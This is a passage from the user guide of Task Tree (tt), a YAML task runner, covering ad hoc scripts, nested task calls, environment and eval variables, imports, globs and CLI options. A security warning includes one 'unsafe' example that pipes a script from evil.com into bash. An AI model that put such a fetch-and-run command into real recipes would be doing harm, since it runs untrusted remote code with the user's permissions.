- **Eliminate repetition**: Define complex paths once, use them multiple times
- **Variable composition**: Combine variables with self-references for clean commands
- **Multiple inputs/outputs**: Reference specific files when tasks have many
- **Complex build pipelines**: Keep commands readable with named artifacts
- **Glob patterns**: Use self-references with glob patterns for dynamic inputs

**Example: Multi-Stage Build:**

```yaml
variables:
  version: "2.1.0"
  platform: "linux"

tasks:
  prepare:
    outputs:
      - builddir: build/{{ var.platform }}-{{ var.version }}
    cmd: mkdir -p {{ self.outputs.builddir }}

  compile:
    deps: [prepare]
    inputs:
      - source: src/main.c
      - headers: include/*.h
    outputs:
      - object: build/{{ var.platform }}-{{ var.version }}/main.o
    cmd: |
      gcc -c {{ self.inputs.source }} \
        -I include \
        -o {{ self.outputs.object }}

  link:
    deps: [compile]
    outputs:
      - executable: build/{{ var.platform }}-{{ var.version }}/app
      - symbols: build/{{ var.platform }}-{{ var.version }}/app.sym
    cmd: |
      gcc build/{{ var.platform }}-{{ var.version }}/main.o \
        -o {{ self.outputs.executable }}
      objcopy --only-keep-debug {{ self.outputs.executable }} {{ self.outputs.symbols }}
```


### Private Tasks

Sometimes you may want to define helper tasks that are useful as dependencies but shouldn't be listed when users run `tt --list`. Mark these tasks as private:

```yaml
tasks:
  # Private helper task - hidden from --list
  setup-deps:
    private: true
    cmd: |
      npm install
      pip install -r requirements.txt

  # Public task that uses the helper
  build:
    deps: [setup-deps]
    cmd: npm run build
```

**Behavior:**
- `tt --list` shows only public tasks (`build` in this example)
- Private tasks can still be executed: `tt setup-deps` works
- Private tasks work normally as dependencies
- By default, all tasks are public (`private: false`)

**Use cases:**
- Internal helper tasks that shouldn't be run directly
- Implementation details you want to hide from users
- Shared setup tasks across multiple public tasks

Note that private tasks remain fully functional - they're only hidden from the list view. Users who know the task name can still execute it directly.


## Ad Hoc Scripts

A script that is a file of its own can use Tasktree for its arguments and help, without a recipe. Write the fields of one task at the top level of a file, and start it with this line:

```yaml
#!/usr/bin/env -S tt -a
desc: Resize a picture
args:
  - picture: { desc: The file to resize }
  - w|width: { type: int, min: 1, default: 800, desc: How wide to make it }
  - keep: { type: bool, default: false, desc: Keep the original }
cmd: |
  {% if arg.keep %}cp "{{ arg.picture }}" "{{ arg.picture }}.orig"{% endif %}
  magick "{{ arg.picture }}" -resize {{ arg.width }} "{{ arg.picture }}"
```

Then make it executable, and run it like any other program:

```
$ chmod +x resize
$ ./resize cat.png --width 400 --keep
$ ./resize --help
Usage: resize [ARGUMENTS]

Resize a picture

Arguments:
  --picture TEXT        The file to resize [required]
  -w, --width INTEGER   How wide to make it [at least 1] [default: 800]
  --keep / --no-keep    Keep the original [default: no]
  -h, --help            Show this message
```

Arguments work as they do [for a task](#giving-arguments-on-the-command-line). The file can have any name, and needs no extension.

The `-S` matters: without it, Linux looks for a program called `tt -a`. Windows does not use the first line, so run `tt -a resize cat.png` there. That works everywhere, and the long form of `-a` is `--ad-hoc`.

### What a Script Can Have

| Field | |
|---|---|
| `cmd` | What to run. The only one that is required |
| `desc` | What the script is for, shown by `--help` |
| `args` | [Its arguments](#parameterised-tasks) |
| `interpreter` | What runs `cmd`: a command, such as `python3`, or a definition with `cmd`, `ext` and `preamble`. The default is `bash`, or `cmd.exe` on Windows |
| `runner` | The definition of [a container](#containerised-runners-docker) or [a Nix devShell](#nix-runners-flake-devshells) to run in |

A script has nothing to refer to by name, so its interpreter and runner are defined in place:

```yaml
#!/usr/bin/env -S tt -a
args:
  - name: { default: world }
runner: { type: containerised, engine: docker, image: "python:3.14-slim" }
interpreter: python3
cmd: print("hello", "{{ arg.name }}")
```

What only makes sense for tasks that work together is an error, which says what to do instead: `deps`, `imports`, `inputs`, `outputs` and `variables`, for example. Use a recipe if you need them.

### Editing a Script

Scripts have a schema of their own, as the one for recipes does not allow their fields at the top level. Name it in a comment below the first line, and editors that use the [YAML language server](https://github.com/redhat-developer/yaml-language-server), such as VS Code with its YAML extension, check the script and complete its fields as you type:

```yaml
#!/usr/bin/env -S tt -a
# yaml-language-server: $schema=https://raw.githubusercontent.com/kevinchannon/tasktree/main/schema/tasktree-script-schema.json
args:
  - name: { default: world }
cmd: echo "hello {{ arg.name }}"
```

- **Your editor has to know that the script is YAML**, which it cannot tell from a name such as `greet`. In VS Code, choose the language at the bottom right of the window, or set it for a whole folder in `.vscode/settings.json`: `"files.associations": { "**/scripts/*": "yaml" }`.
- **To work offline**, or to keep to the version of Task Tree that you have, save the schema with `tt -a --schema > script-schema.json`. Then give its path in the comment, which can be relative to the script: `$schema=script-schema.json`.
- The [language server](#language-server-lsp) suggests the script's arguments after `{{ arg.`.

### How a Script Runs

- **It runs every time**, and no state is saved.
- **It runs in the folder that you call it from**, which is also `{{ tt.project_root }}`. `{{ tt.recipe_dir }}` is the folder that the script is in, for finding files that come with it, even if you run it through a link. `{{ tt.task_name }}` is its file name.
- **Config files are ignored**, whether they are for the project, the user or the machine. A script then does the same for everyone who runs it. So are any recipes in the folder, though a `tt` in `cmd` uses them as usual.
- **All you see is the output of its command**, so it can be used in a pipeline. The script's exit code is the command's own. Tasktree only prints an error, to stderr, if it cannot start the command, for example because of a wrong argument. `tt --log-level debug -a resize …` also shows what Tasktree is doing, on stderr.
- **Other options of `tt` cannot be used with `-a`**, apart from `--log-level`, and `--schema` [without a script](#editing-a-script). What comes after the script's name belongs to the script.

In a container:

- A relative `dockerfile`, `context` or Nix `flake` is looked up in the script's folder. Relative `volumes` are in the folder that you call it from.
- **The folder that you call it from is mounted**, so that the command can use the files there. Take care where you run a script whose image you do not trust: in your home folder, it can read and change everything that you have there.
- Piped input is passed on. Docker takes all of it, even if the command reads none, so in a loop that reads a list, run the script with `< /dev/null`.
- Building or pulling the image is silent unless it fails, so the first run can seem to hang for a while.


## Nested Task Invocations

Task Tree supports **inline task composition** - tasks can invoke other tasks during their execution by calling `tt <task-name>` (or `python3 -m tasktree <task-name>`) within their `cmd`. This enables orchestrating multi-step workflows where the ordering of subtask invocations relative to other commands matters.

### Basic Usage

```yaml
tasks:
  generate:
    outputs: [src/generated.rs]
    cmd: python codegen.py

  build:
    outputs: [target/release/bin]
    cmd: |
      tt generate
      cargo build --release
```

Running `tt build` first ensures code generation is up-to-date, then compiles. This differs from using `deps: [generate]` because the invocation happens at a specific point within the command sequence.

### State Management

When a task calls `tt <subtask>`, the nested `tt` process independently reads and writes the state file. Task Tree automatically handles state synchronization:

1. Parent task loads state and begins execution
2. Parent's `cmd` invokes `tt child` as a subprocess
3. Child `tt` process reads state, executes if needed, writes updated state
4. After `cmd` completes, parent reloads state from disk (capturing child's updates)
5. Parent updates its own state entry and writes back

This ensures nested task state changes are preserved without manual coordination.

### Incrementality

Nested invocations benefit from normal incremental execution. If a parent task calls `tt child` and child's inputs haven't changed, child will skip execution:

```yaml
tasks:
  child:
    outputs: [data.json]
    cmd: curl https://api.example.com/data > data.json

  parent:
    cmd: |
      echo "Fetching data..."
      tt child
      echo "Processing data..."
      python process.py data.json
```

Running `tt parent` twice will skip `child` on the second run if `data.json` is fresh.

### Forcing Nested Calls

When a task is forced, the `tt` calls in its command are forced too. `tt --force parent` runs `parent`, its dependencies, everything that its command calls with `tt`, and their dependencies, whether or not they are up to date.

`tt --only parent` forces the calls in the command as well, because `--only` implies `--force`. It skips the dependencies of `parent` itself, but not those of the tasks that the command calls. To skip those too, write `tt --only child` in the command.

A task that is called more than once runs each time in a forced run.

For a task that runs in a container, this needs version 1.5.0 or later of `tt` inside the image.

To leave one call out, clear `TT_FORCE` for it. In a POSIX shell:

```yaml
tasks:
  parent:
    cmd: |
      TT_FORCE= tt child   # Skipped if it is up to date, even with --force
      python process.py data.json
```

In a Windows `cmd` script, put `set TT_FORCE=` on the line before the call. It applies to the calls after it too, until `set TT_FORCE=1`.

### Use Cases

**Interleaved execution:**
```yaml
tasks:
  setup:
    outputs: [.env]
    cmd: python setup_env.py

  migrate:
    outputs: [db/schema.sql]
    cmd: python migrate.py

  deploy:
    cmd: |
      tt setup
      docker-compose up -d
      tt migrate
      docker-compose restart app
```

**Conditional subtasks:**
```yaml
tasks:
  check:
    cmd: ./health_check.sh

  deploy:
    cmd: |
      tt check || echo "Warning: health check failed"
      ./deploy.sh
      tt check
```

**Multiple invocations:**
```yaml
tasks:
  child1:
    outputs: [out1.txt]
    cmd: echo "child1" > out1.txt

  child2:
    outputs: [out2.txt]
    cmd: echo "child2" > out2.txt

  parent:
    cmd: |
      tt child1
      echo "Between tasks..."
      tt child2
      echo "Done"
```

### Error Handling

Nested task invocations follow normal shell error propagation. If a nested `tt` call fails (exits with a non-zero code), the parent task's `cmd` will fail according to standard shell behavior:

```yaml
tasks:
  risky-task:
    cmd: exit 1  # Fails

  parent:
    cmd: |
      set -e  # Exit on error
      tt risky-task  # Parent fails here if risky-task fails
      echo "This won't run"
```

For conditional execution or error recovery, use standard shell constructs:

```yaml
tasks:
  optional-task:
    cmd: ./might-fail.sh

  parent:
    cmd: |
      tt optional-task || echo "Task failed, continuing anyway"
      echo "This always runs"
```

### Recursion Detection

Task Tree automatically detects and prevents infinite recursion in nested task invocations:

#### Direct Recursion

A task calling itself is detected immediately:

```yaml
tasks:
  self-caller:
    cmd: |
      echo "Before"
      tt self-caller  # ❌ ERROR: Recursion detected
      echo "After (never reached)"
```

**Error message:**
```
Recursion detected in task invocation chain:
self-caller → self-caller

Task 'self-caller' is already running in the call chain.
This would create an infinite loop.
```

#### Indirect Recursion

Cycles involving multiple tasks are also detected:

```yaml
tasks:
  task-a:
    cmd: |
      echo "Task A"
      tt task-b

  task-b:
    cmd: |
      echo "Task B"
      tt task-c

  task-c:
    cmd: |
      echo "Task C"
      tt task-a  # ❌ ERROR: Creates cycle A → B → C → A
```

**Error message:**
```
Recursion detected in task invocation chain:
task-a → task-b → task-c → task-a

Task 'task-a' is already running in the call chain.
This would create an infinite loop.
```

#### How It Works

Task Tree tracks the call chain via the `TT_CALL_CHAIN` environment variable, which contains a comma-separated list of task names currently in execution:

- **Top-level invocation**: `TT_CALL_CHAIN` is empty
- **Nested invocation**: Each task adds its name to the chain before executing its `cmd`
- **Cycle detection**: Before executing, each task checks if its name already appears in the chain

For imported tasks, fully-qualified names (including import prefix) are used to avoid false positives.

#### Deep Nesting Without Cycles

Deep call chains are fully supported as long as they don't form cycles:

```yaml
tasks:
  level-1:
    cmd: |
      echo "Level 1"
      tt level-2

  level-2:
    cmd: |
      echo "Level 2"
      tt level-3

  level-3:
    cmd: |
      echo "Level 3"
      tt level-4

  level-4:
    cmd: echo "Level 4"  # ✅ Works fine - no cycle
```

### Limitations

- **Sequential execution**: Nested calls must run sequentially. Parallel invocations (e.g., using `&`) are not supported.
- **Docker-in-Docker**: Switching between different containerized runners is not supported.
- **File permissions**: In Docker containers, the state files live in the project root, which is bind-mounted from the host. If the container runs as a different user (via Docker USER directive), ensure the user has read/write permissions on `.tasktree/state/`. Consider using user mapping (`docker run --user`) to maintain consistent UIDs.

**⚠️ Warning**: Do not use shell backgrounding (`&`) with nested calls. Running nested tasks in parallel (e.g., `tt task1 & tt task2`) will cause state file corruption.

### Notes

- The `tt` binary (or `python3 -m tasktree`) must be available in the execution environment's PATH.
- For Docker tasks, `tt` must be installed inside the container image.
- Nested invocations work with all task features: arguments, dependencies, inputs/outputs, etc.
- State file access is sequential - no locking or concurrency handling is needed.
- State files live in `.tasktree/state/` in the project root. Because the project root is bind-mounted into the container, nested `tt` calls read and write the very same files with no special container-specific mount. Those that a container creates as root are given to the owner of the project, so you can still use them on the host.

### Environment Variables (Internal)

Task Tree sets these environment variables internally for nested invocation support:

- **`TT_CALL_CHAIN`**: Comma-separated list of task names in the current call stack (e.g., `"parent,child,grandchild"`). Used for recursion detection. Empty for top-level invocations.
- **`TT_FORCE`**: Set to `1` for the command of a task that is forced, with `--force` or `--only`. A `tt` started with `TT_FORCE=1` behaves as if it was given `--force`. Any other value does nothing.
- **`TT_CONTAINERIZED_RUNNER`**: Name of the current Docker runner (only set when running inside a container). Used to prevent Docker-in-Docker across different runners within the same project. Value is empty string for non-containerized execution.
- **`TT_PROJECT_ROOT`**: Container path to the project root directory (only set when running inside a container). Used to detect cross-project invocations. Contains the *container path* (not host path) resolved from volume mount specifications.

These variables are managed automatically and generally don't require user interaction. They may be useful for debugging nested invocation issues.

**Debugging tips:**

To inspect these variables inside a Docker task:

```yaml
tasks:
  debug:
    runner: builder
    cmd: |
      echo "Call chain: $TT_CALL_CHAIN"
      echo "Container runner: $TT_CONTAINERIZED_RUNNER"
      echo "Project root: $TT_PROJECT_ROOT"
```

Empty values indicate the variable is not set (e.g., `TT_CONTAINERIZED_RUNNER` is empty for local execution).


## Environment Variables

Task Tree supports reading environment variables in two ways:

### Direct Substitution

Reference environment variables directly in task commands using `{{ env.VAR_NAME }}`:

```yaml
tasks:
  deploy:
    args: [target]
    cmd: |
      echo "Deploying to {{ arg.target }}"
      echo "User: {{ env.USER }}"
      scp package.tar.gz {{ env.DEPLOY_USER }}@{{ arg.target }}:/opt/
```

```bash
export DEPLOY_USER=admin
tt deploy production
```

Environment variables are resolved at execution time, just before the task runs.

### Via Variables Section

For more complex scenarios, define environment variables in the `variables` section:

```yaml
variables:
  # Required env var (error if not set)
  api_key: { env: API_KEY }

  # Optional env var with default
  port: { env: PORT, default: "8080" }
  log_level: { env: LOG_LEVEL, default: "info" }

  # Or using string substitution
  deploy_user: "{{ env.DEPLOY_USER }}"

  # Compose with other variables
  connection: "{{ var.db_host }}:5432"
  api_url: "https://{{ var.db_host }}/api"

tasks:
  deploy:
    cmd: |
      curl -H "Authorization: Bearer {{ var.api_key }}" {{ var.api_url }}
      ssh {{ var.deploy_user }}@{{ var.db_host }} /opt/deploy.sh
```

**Key differences:**
- **`{ env: VAR }`** — Resolved at parse time (when `tt` starts)
- **`"{{ env.VAR }}"`** — Resolved at parse time in variables, execution time in tasks
- **Direct `{{ env.VAR }}`** — Resolved at execution time

### When to Use Which

**Use direct substitution** (`{{ env.VAR }}`) when:
- You need simple, one-off environment variable references
- The value is used in a single place
- You want the value resolved at execution time

**Use variables section** when:
- You need to compose values from multiple sources
- The same value is used in multiple places
- You need variable-in-variable expansion

**Examples:**

```yaml
variables:
  # Compose configuration from environment
  home: { env: HOME }
  config_dir: "{{ var.home }}/.myapp"

tasks:
  # Direct reference for simple cases
  show-user:
    cmd: echo "Running as {{ env.USER }}"

  # Mixed usage
  deploy:
    args: [app]
    cmd: |
      echo "Config: {{ var.config_dir }}"
      echo "Deploying {{ arg.app }} as {{ env.DEPLOY_USER }}"
```

**Environment variable values are always strings**, even if they look like numbers.

### Working Directory

Environment variables work in `working_dir` as well:

```yaml
tasks:
  build:
    working_dir: "{{ env.BUILD_DIR }}"
    cmd: make all
```

### Evaluating Commands in Variables

Variables can be populated by executing shell commands using `{ eval: command }`:

```yaml
variables:
  git_hash: { eval: "git rev-parse --short HEAD" }
  timestamp: { eval: "date +%Y%m%d-%H%M%S" }
  image_tag: "myapp:{{ var.git_hash }}"

tasks:
  build:
    cmd: docker build -t {{ var.image_tag }} .
```

**Execution:**

- Commands are executed when `tt` starts (parse time), before any task execution
- Each variable's command runs [at most once per `tt` command](#how-often-commands-run)
- The command is filled in before it runs. It can use `{{ var.* }}`, `{{ env.* }}` and the `{{ tt.* }}` that do not depend on a task, such as `cat "{{ var.path }}"`. As in a task's `cmd`, values go in as they are, so quote them if they may hold spaces or other special characters.
- `{{ arg.* }}`, `{{ self.* }}`, `{{ dep.* }}`, `{{ tt.task_name }}`, `{{ tt.working_dir }}` and the timestamps cannot be used, because no task is running yet
- The output is [used exactly as it is](#text-is-expanded-once)
- Working directory is the recipe file location
- Uses `default_env` shell if specified in the recipe, otherwise platform default (bash on Unix, cmd on Windows)
- Stdout is captured as the variable value
- Stderr is ignored (or printed to terminal, not captured)
- Trailing newline is automatically stripped (like `{ read: ... }`)

**Exit codes:**

Commands must succeed (exit code 0) or `tt` will fail with an error:

```
Command failed for variable 'git_hash': git rev-parse --short HEAD
Exit code: 128
stderr: fatal: not a git repository (or any of the parent directories): .git

Ensure the command succeeds when run from the recipe file location.
```

#### How often commands run

Each `eval:` variable runs at most once per `tt` command, and only if something uses it. Everything in that run sees the same value: tasks, their dependencies, arguments and runners, and other variables. You can rely on this.

- **The next `tt` command runs it again**, including one that only prints, such as `tt --list`, if it shows something that uses the variable. Avoid commands with side effects.
- **A `tt` in a task's `cmd` is a command of its own**, so it evaluates the variables that it uses again.
- **Two variables with the same command each run it.** To run it once, use one variable in the other: `image_tag: "{{ var.git_hash }}"`.

**⚠️ Security Warning**

The `{ eval: command }` feature executes shell commands with your current permissions when `tt` starts.

**DO NOT** use recipes from untrusted sources that contain `{ eval: ... }`.

Commands execute with:
- Your current user permissions
- Access to your environment variables
- The recipe file directory as working directory

**Best practices:**
- Only use `eval` in recipes you've written or thoroughly reviewed
- Avoid complex commands with side effects
- Prefer `{ read: file }` or `{ env: VAR }` when possible
- Use for read-only operations (git info, vault reads, system info)

**Example safe uses:**

```yaml
variables:
  # Version control information
  version: { eval: "git describe --tags" }
  commit: { eval: "git rev-parse HEAD" }
  branch: { eval: "git rev-parse --abbrev-ref HEAD" }

  # System information
  hostname: { eval: "hostname" }
  username: { eval: "whoami" }

  # Secrets management (read-only)
  vault_token: { eval: "vault read -field=token secret/api" }
```

**Example unsafe uses:**

```yaml
variables:
  # DON'T DO THIS - modifies state at parse time
  counter: { eval: "expr $(cat counter) + 1 > counter && cat counter" }

  # DON'T DO THIS - downloads and executes code
  script: { eval: "curl https://evil.com/script.sh | bash" }
```

**Use cases:**

1. **Version control info** - Embed git commit hashes, tags, or branch names in builds
2. **Secrets management** - Read API tokens from secret vaults (Vault, AWS Secrets Manager, etc.)
3. **System information** - Capture hostname, username, or timestamp for deployments
4. **Dynamic configuration** - Read values from external tools or configuration systems

**Type handling:**

Eval output is always a string, even if the command outputs a number:

```yaml
variables:
  port: { eval: "echo 8080" }  # port = "8080" (string, not int)
```

**Performance note:**

Every `{ eval: ... }` runs a subprocess at parse time, adding startup latency. For frequently-run tasks, consider caching results in files or using `{ read: ... }` to read pre-computed values.

## Built-in Variables

Task Tree provides system-provided variables that tasks can reference using `{{ tt.variable_name }}` syntax. These provide access to common system information without requiring manual configuration.

### Available Variables

| Variable | Description | Example Value |
|----------|-------------|---------------|
| `{{ tt.project_root }}` | Absolute path to project root (where `.tasktree/` lives) | `/home/user/myproject` |
| `{{ tt.recipe_dir }}` | Absolute path to directory containing the recipe file | `/home/user/myproject` or `/home/user/myproject/subdir` |
| `{{ tt.task_name }}` | Name of currently executing task | `build` |
| `{{ tt.working_dir }}` | Absolute path to task's effective working directory | `/home/user/myproject/src` |
| `{{ tt.timestamp }}` | ISO8601 timestamp when task started execution | `2024-12-28T14:30:45Z` |
| `{{ tt.timestamp_unix }}` | Unix epoch timestamp when task started | `1703772645` |
| `{{ tt.user_home }}` | Current user's home directory (cross-platform) | `/home/user` or `C:\Users\user` |
| `{{ tt.user_name }}` | Current username | `alice` |
| `{{ tt.uid }}` | Host numeric user ID (POSIX only) | `501` |
| `{{ tt.gid }}` | Host numeric group ID (POSIX only) | `20` |

### Usage Examples

**Logging with timestamps:**

```yaml
tasks:
  build:
    cmd: |
      echo "Building {{ tt.task_name }} at {{ tt.timestamp }}"
      cargo build --release
```

**Artifact naming:**

```yaml
tasks:
  package:
    deps: [build]
    cmd: |
      mkdir -p {{ tt.project_root }}/dist
      tar czf {{ tt.project_root }}/dist/app-{{ tt.timestamp_unix }}.tar.gz target/release/
```

**Cross-platform paths:**

```yaml
tasks:
  copy-config:
    cmd: cp config.yaml {{ tt.user_home }}/.myapp/config.yaml
```

**Mixed with other variables:**

```yaml
variables:
  version: { eval: "git describe --tags" }

tasks:
  deploy:
    args: [environment]
    cmd: |
      echo "Deploying version {{ var.version }} to {{ arg.environment }}"
      echo "From {{ tt.project_root }} by {{ tt.user_name }}"
      ./deploy.sh {{ arg.environment }}
```

### Important Notes

- **Timestamp consistency**: The same timestamp is used throughout a single task execution (all references to `{{ tt.timestamp }}` and `{{ tt.timestamp_unix }}` within one task will have identical values)
- **Working directory**: `{{ tt.working_dir }}` is the folder that the task runs in, from its own `working_dir` and [its runner's](#execution-runners), or the project root if neither is set. For a containerised runner it is a folder on the host, and leaves out the runner's `working_dir`
- **Recipe vs Project**: `{{ tt.recipe_dir }}` points to where the recipe file is located, while `{{ tt.project_root }}` points to where the `.tasktree/` folder is (usually the same, but can differ)
- **Username fallback**: If `os.getlogin()` fails, `{{ tt.user_name }}` falls back to `$USER` or `$USERNAME` environment variables, or `"unknown"` if neither is set
- **`{{ tt.uid }}` / `{{ tt.gid }}` are POSIX only**: `os.getuid()`/`os.getgid()` don't exist on Windows, so these variables are not defined there — referencing them fails rather than rendering an empty value, unless you [give a default](#when-a-name-does-not-exist). In a runner field that surfaces as the usual "built-in variable not defined" error; in a task `cmd` it surfaces as the template engine's undefined-variable error for the task. They exist primarily to pass the host UID/GID as Docker build args; see [Containerised Runners (Docker)](#containerised-runners-docker)

## File Imports

Split task definitions across multiple files for better organisation:

```yaml
# tasktree.yaml
imports:
  - file: build/tasks.yml
    as: build
  - file: deploy/tasks.yml
    as: deploy

tasks:
  test:
    deps: [build.compile, build.test-compile]
    cmd: ./run-tests.sh

  ci:
    deps: [build.all, test, deploy.staging]
```

Imported tasks are namespaced and can be referenced as dependencies. Each imported file is self-contained—it cannot depend on tasks in the importing file.

### Listing Imported Tasks

`tt --list` does not expand imports. Each import gets one row, above your own tasks:

```
$ tt --list
  build     Compile and package
  deploy    deploy-related tasks
  test      Run the tests
```

Here `test` is a task in this file, while `build` and `deploy` are import labels. Give a label to list what is inside it, joining nested labels with dots:

```bash
tt --list build          # tasks in the file imported as 'build'
tt --list build.docker   # tasks in the file that one imports as 'docker'
```

`--list` can be left out. `tt -T build.tasks`, with no task, prints what `tt -T build.tasks --list` does, and a label given where a task is expected lists that import:

```bash
tt build           # no task called 'build', so list the import of that name
tt build.docker
```

If a task and an import share a name, the task runs. A name that is neither prints an error followed by the top-level list, and exits with code 1.

A label's row reads `<label>-related tasks` unless the imported file has a top-level `description`:

```yaml
# build/tasks.yml
description: Compile and package

tasks:
  compile:
    cmd: make
```

The description is printed as written; `{{ ... }}` expressions in it are not substituted. An import with no public tasks anywhere beneath it is left out, and listing it by name prints `No available tasks`.

`--force`, `--only`, `--runner` and `--interpreter` only apply to running a task, so giving one with an import label is an error.

### Runner Overrides with Imports

You can override the runner for all non-pinned tasks in an imported file using the `run_in` option:

```yaml
# tasktree.yaml
runners:
  docker:
    type: containerised
    engine: docker
    dockerfile: Dockerfile
    context: .

imports:
  - file: build/tasks.yml
    as: build
    run_in: docker  # Override runner for all non-pinned tasks

tasks:
  deploy:
    deps: [build.compile]
    cmd: ./deploy.sh
```

**Runner selection for imported tasks:**

1. **Pinned tasks** (`pin_runner: true`) always use their explicitly specified runner
2. **Non-pinned tasks** use the `run_in` blanket override from the import statement
3. **Tasks without explicit runners** and no import override use the default runner

**Selective runner import:**

Only runners referenced by pinned tasks are imported from the file. This prevents namespace pollution and allows you to provide blanket overrides for non-pinned tasks:

```yaml
# build.yaml
runners:
  native:
    interpreter:
      cmd: /bin/bash
  cross-compile:
    interpreter:
      cmd: /bin/bash

tasks:
  compile:
    runner: native
    pin_runner: true  # Brings native runner with it
    cmd: gcc -o app main.c

  test:
    cmd: ./app  # No explicit runner, will use blanket override
```

```yaml
# tasktree.yaml
runners:
  docker:
    type: containerised
    engine: docker
    dockerfile: Dockerfile

imports:
  - file: build.yaml
    as: build
    run_in: docker  # Override for non-pinned tasks

tasks:
  ci:
    deps: [build.compile, build.test]
    cmd: echo done
```

In this example:
- `build.compile` uses `build.native` (pinned, so native runner is imported)
- `build.test` uses `docker` (not pinned, uses blanket override)
- `build.cross-compile` runner is NOT imported (not used by any pinned task)

## Glob Patterns

Input and output patterns are looked up in the filesystem of the task's runner, and mean the same thing in every runner. Tasktree interprets them itself, so it does not matter which shell the runner has, or which globs that shell supports.

| Pattern | Matches | Example |
|---|---|---|
| `?` | one character, but not `/` | `log.?` |
| `*` | any number of characters, but not `/` | `src/*.rs` |
| `[abc]`, `[a-z]` | one character in the set | `part[0-9].csv` |
| `[!abc]` | one character not in the set | `[!_]*.py` |
| `**` | any number of directories, including none | `src/**/*.rs` |
| `**` at the end | every file below, at any depth | `assets/**` |
| `{a,b}` | either alternative | `src/**/*.{js,ts}` |

- **Only files match**, never directories. To track everything in a directory, use `assets/**`.
- **Hidden files match** like any others.
- **Wildcards are case-sensitive** on every platform: `*.c` does not match `MAIN.C`. A part of a pattern with no wildcard in it is looked up by name, so there it is up to the filesystem, and those of Windows and macOS usually ignore case.
- **`{a,b}` is the same as writing a pattern for each alternative**, so in `outputs` there must be a file for each. Groups can be nested, as in `{a,b/{c,d}}`. A group cannot start with `{{`, which begins a template.
- **`**` must be a whole path segment.** Anywhere else, as in `a**.js`, it means `*`.
- **`**` does not go through links to directories**, but the other parts of a pattern do. If `packages/one` is a link, `packages/*/src/*.ts` finds files in it and `packages/**/*.ts` does not.
- **To match a special character itself, put it in brackets:** `x[[]1].js` matches `x[1].js`, and `[*]` matches `*`.
- **On Windows, `\` can be used in place of `/`**, for host and containerised tasks alike. Elsewhere it is an ordinary character in a file name.

Exclusions (`!pattern`) and extended globs such as `+(a|b)` are not supported.

**Quoting.** YAML gives some characters a meaning of their own. Put a pattern in single quotes if it starts with `*`, `{`, `[` or `!`, or if it contains a `{a,b}` group and is in a `[...]` list. Do not put a pattern containing `\` in double quotes, where YAML treats it as an escape:

```yaml
tasks:
  bundle:
    inputs:
      - src/**/*.{js,ts}
      - '**/*.css'
      - '{package,tsconfig}.json'
    outputs: ['dist/app.{js,css}']
    cmd: npm run build
```

**Patterns in commands.** `{{ self.inputs.name }}` puts the pattern into the command as you wrote it, so there it is the task's own shell that interprets it.

**Containers.** Files are looked up with the image's own `sh`, `find` and `stat`, which nearly every image has. If one is missing, the task still works but runs every time, with a warning naming what is missing.

## State Management

### How State Works

Each task is identified by a hash of its definition. The hash includes:

- Command to execute
- Output patterns
- Working directory
- Argument definitions
- Execution runner

State tracks:
- When the task last ran
- Timestamps of input files at that time

Tasks are re-run when their definition changes, inputs are newer than the last run, or the runner changes.

### What's Not In The Hash

Changes to these don't invalidate cached state:

- Task name (tasks can be renamed freely)
- Descriptions of the task and its arguments
- Dependencies (only affects execution order)
- Explicit inputs (tracked by timestamp, not definition)
- Short names of arguments

### Automatic Cleanup

At the start of each invocation, state is checked for invalid task hashes and non-existent ones are automatically removed. Delete a task from your recipe file and its state disappears the next time you run `tt <cmd>`

## Command-Line Options

Task Tree provides several command-line options for controlling task execution:

### Recipe File Selection

Task Tree automatically discovers recipe files in the current directory and parent directories. You can also explicitly specify which file to use.

**Automatic Discovery:**

Task Tree searches for recipe files in the following order of preference:

1. **Standard recipe files** (searched first, in order):
   - `tasktree.yaml`
   - `tasktree.yml`
   - `tt.yaml`

2. **Import files** (searched only if no standard files found):
   - `*.tasks` files (e.g., `build.tasks`, `deploy.tasks`)

If multiple files of the same priority level exist in the same directory, Task Tree will report an error and ask you to specify which file to use with `--tasks`.

**Manual Selection:**

```bash
# Specify a recipe file explicitly
tt --tasks build.tasks build
tt -T custom-recipe.yaml test

# Useful when you have multiple recipe files in the same directory
tt --tasks ci.yaml deploy
```

**File Search Behavior:**

- Task Tree searches **upward** from the current directory to find recipe files
- **Standard recipe files** (`.yaml`/`.yml`) are always preferred over `*.tasks` files
- `*.tasks` files are typically used for imports and are only used as main recipes if no standard files exist
- The project root, where state is kept, is the directory containing the recipe file that was found. With `--tasks`, it is the current directory

To run a file that has just one task's fields, see [Ad Hoc Scripts](#ad-hoc-scripts).

### Execution Control

```bash
# Force re-run (ignore freshness checks), including tasks that a command calls with tt
tt --force build
tt -f build

# Run only the specified task, skip dependencies (implies --force)
tt --only deploy
tt -o deploy

# Override runner for all tasks
tt --runner python analyze
tt -r powershell build

# Control task subprocess output display
tt --task-output all build     # Show both stdout and stderr (default)
tt --task-output out test      # Show only stdout
tt --task-output err deploy    # Show only stderr
tt --task-output on-err ci     # Show stderr only if task fails
tt --task-output none build    # Suppress all task output
tt -O none build               # Short form
```

### Information Commands

```bash
# List all available tasks
tt --list
tt -l

# Show what a task is for and the arguments it takes
tt deploy --help
tt deploy -h

# Show detailed task definition
tt --show build

# Show dependency tree (without execution)
tt --tree deploy

# Show version
tt --version
tt -v

# Create a blank recipe file
tt --init
```

### Built-in Documentation

```bash
# Print this whole guide
tt --docs

# Print the JSON schema for recipe files
tt --schema

# Print the JSON schema for ad hoc scripts
tt -a --schema
```

They print what belongs to the version of Task Tree you have installed, and work offline and outside a project. They are handy for AI agents, which would otherwise have to find and download this guide.

The guide is long, so search it or save it to a file:

```bash
tt --docs | grep -n -i -C5 'parameterized'
tt --docs > tasktree-guide.md
```

`tt --docs` adds a short note to the start and end of the guide that tells agents to do the same. `tt --schema` prints only the schema, so you can pipe it to any tool that reads JSON.

### State Management

```bash
# Remove the state of all recipes in the project (reset task cache)
tt --clean
```

### Updating Runner Images

```bash
# Pull the images that the recipe's runners use
tt --pull-runners

# Pull the image of one runner
tt --pull-runners py

# Only report which images have an update
tt --check-runner-updates
```

See [Updating images](#updating-images).

### Common Workflows

```bash
# Fresh build of everything
tt --force build

# Run a task without rebuilding dependencies
tt --only test

# Test with a different shell/runner
tt --runner python test

# Force rebuild and deploy
tt --force deploy production
```

### Logging Control

Task Tree provides fine-grained control over diagnostic logging verbosity through the `--log-level` flag. This allows you to adjust the amount of information displayed about task execution, from minimal error-only output to detailed trace logging.

**Log Levels:**

```bash
# Show only fatal errors (malformed task files, missing dependencies)
tt --log-level fatal build

# Show fatal errors and task execution failures
tt --log-level error build

